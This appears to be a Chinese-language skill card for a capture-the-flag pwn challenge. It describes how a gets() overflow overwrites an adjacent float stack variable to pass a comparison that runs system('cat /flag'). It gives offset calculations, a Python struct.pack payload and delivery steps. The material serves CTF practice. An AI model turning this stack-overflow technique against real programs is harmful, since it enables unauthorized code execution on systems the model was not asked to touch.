---
id: gets-overflow-adjacent-float-local-pack-f
name: gets 溢出覆盖相邻 float 局部变量：按 rbp 偏移算 padding + struct.pack('<f') 精确命中比较
description: gets 缓冲区与 float 局部变量同栈帧时，用 rbp 偏移算 padding 后写 4 字节 IEEE754 小端 float 命中 ucomiss 比较，无需覆盖返回地址
tags: [pwn, harvested]
stage: search
domain: [pwn]
phase: expert
source: harvested
imported_at: 2026-12-03
---

# gets 溢出覆盖相邻 float 局部变量：按 rbp 偏移算 padding + struct.pack('<f') 精确命中比较

## 触发信号
- 反汇编里同一函数内同时出现：`lea -0xNN(%rbp),%rax` + `call gets@plt`（无长度限制），以及 `movss %xmm0,-0xM(%rbp)` 这类把 float 存到栈上的局部变量。
- 之后有 `ucomiss -0xM(%rbp),%xmm?` / `ucomiss 0x????(%rip),%xmm?` 与 `.rodata` 里的 float 常量比较，相等分支里 `call system@plt`，参数是 `cat /flag` 之类字符串。
- `.rodata` 里同时出现提示文案（如 "Its value should be 11.28125"）和命令字符串 → 提示文案直接给出目标 float 值，不用猜。
- 团队默认按「溢出 → 覆盖 saved rbp + 返回地址 → ret2win」推进，却找不到 win 符号（因为根本没有独立 win，逻辑就在当前函数里）。

## 步骤
1. **从反汇编读出两个偏移**，不要靠试：
   - `lea -0x30(%rbp),%rax` → 缓冲区 `buf` 在 `rbp-0x30`
   - `movss %xmm0,-0x4(%rbp)` → float 局部变量在 `rbp-0x4`
   - padding = 0x30 − 0x4 = **0x2c (44) 字节**（缓冲区起点到 float 起点）
2. **确认比较常量**：`ucomiss` 的操作数地址（如 `0x4007f4`）是 `.rodata` 里的 4 字节 float。直接读文件字节验证，别信提示文案：
   ```python
   import struct
   d = open('attachment.bin','rb').read()
   print(struct.unpack('<f', d[0x7f4:0x7f8]))   # (11.28125,)
   ```
   注意 `.rodata` 的 vaddr 与文件偏移在无 PIE 小二进制里通常相等（`0x400000` 段 offset 0），但严格做法是用 program header 的 `p_offset/p_vaddr` 换算。
3. **用 `struct.pack('<f', v)` 打包 4 字节**，并回读自检：
   ```python
   payload = b'A'*0x2c + struct.pack('<f', 11.28125)
   assert len(payload) == 48
   assert struct.unpack('<f', payload[0x2c:0x30])[0] == 11.28125
   print(payload.hex())   # ...41 41 00 80 34 41
   ```
   11.28125 = 0x41348000，小端字节 `00 80 34 41`。
4. **payload 到此为止，不要继续写 saved rbp / 返回地址**：比较通过后当前函数自己 `call system("cat /flag")`，多写 8 字节反而可能踩坏后续栈帧。总长 48 字节即可。
5. **远程投递**：`send_input(hex=payload.hex())`。gets 读到 `\n` 为止，payload 里没有 `\n`（`0x0a`）就安全；若目标 float 字节里含 `0x0a`（如 10.0 = `00 00 20 41` 不含，但某些值会），需确认 gets 的终止行为或改用不含换行的等价输入路径。
6. 若比较通过后仍崩在 `movaps`（system/printf 的 SSE 对齐），说明该函数是被 `call` 进来的、栈已对齐，通常不需要 ret gadget；只有「跳到另一个函数」才需要按 ABI 补 `ret`。

## 证据
- 反汇编：`sub $0x30,%rsp`；`movss %xmm0,-0x4(%rbp)`；`lea -0x30(%rbp),%rax` + `call gets@plt`；`ucomiss 0x4007f4`；相等分支 `lea 0x4007cc(%rip),%rdi`（`cat /flag`）+ `call system@plt`。
- `.rodata` dump：`Its value should be 11.28125\0` 与 `cat /flag\0` 相邻；`struct.unpack('<f', d[0x7f4:0x7f8])` → `(11.28125,)`。
- 本地自检：`struct.pack('<f', 11.28125).hex()` = `00803441`，`unpack` 回读 = 11.28125；payload 长度 48，`payload[0x2c:0x30]` 解包 = 11.28125。
- 远程：投递 48 字节 payload 后服务端直接输出 flag（`Let's guess the number.` 之后即 flag 行）。

## 坑
- **别用 `struct.pack('<d', v)`**：double 是 8 字节（`0000000000902640`），会多踩 4 字节到 float 之后的栈内容，且比较读的是 4 字节 float，值也对不上。
- **别用大端 `'>f'`**：得到 `41348000`，与内存里 `00 80 34 41` 相反，`ucomiss` 必然不等。
- **别把十进制字符串 `11.28125` 当 payload**：`gets` 读的是原始字节，8 个 ASCII 字符（`31 31 2e ...`）会被当成 float 位模式，值完全不对。只有 `scanf("%f")` 才吃 ASCII。
- **别默认要覆盖返回地址**：本题逻辑在同一函数内，padding 只到 float 变量为止；写满 48+8+8 反而破坏栈。先看比较通过后是否 `call system`，再决定要不要 ret2win。
- **偏移是「缓冲区起点到目标变量起点」的差**，不是「缓冲区大小 + 8」；`sub $0x30,%rsp` 只说明帧大小，真实位置看 `lea`/`movss` 的 rbp 相对偏移。
- **float 精确可表示性**：11.28125 = 11 + 9/32，二进制有限位，`==` 比较可精确命中；若提示值是 0.1 这类无限循环小数，`ucomiss` 的 `je` 几乎不可能命中，此时应改走溢出覆盖返回地址路线。
- **`ucomiss` 的 NaN 语义**：输入 NaN 时 ZF/PF/CF 全置 1，若判断写成 `jne`/`jp` 可能被绕过；但本题是 `je` 且值精确，直接给正确 float 最省事。
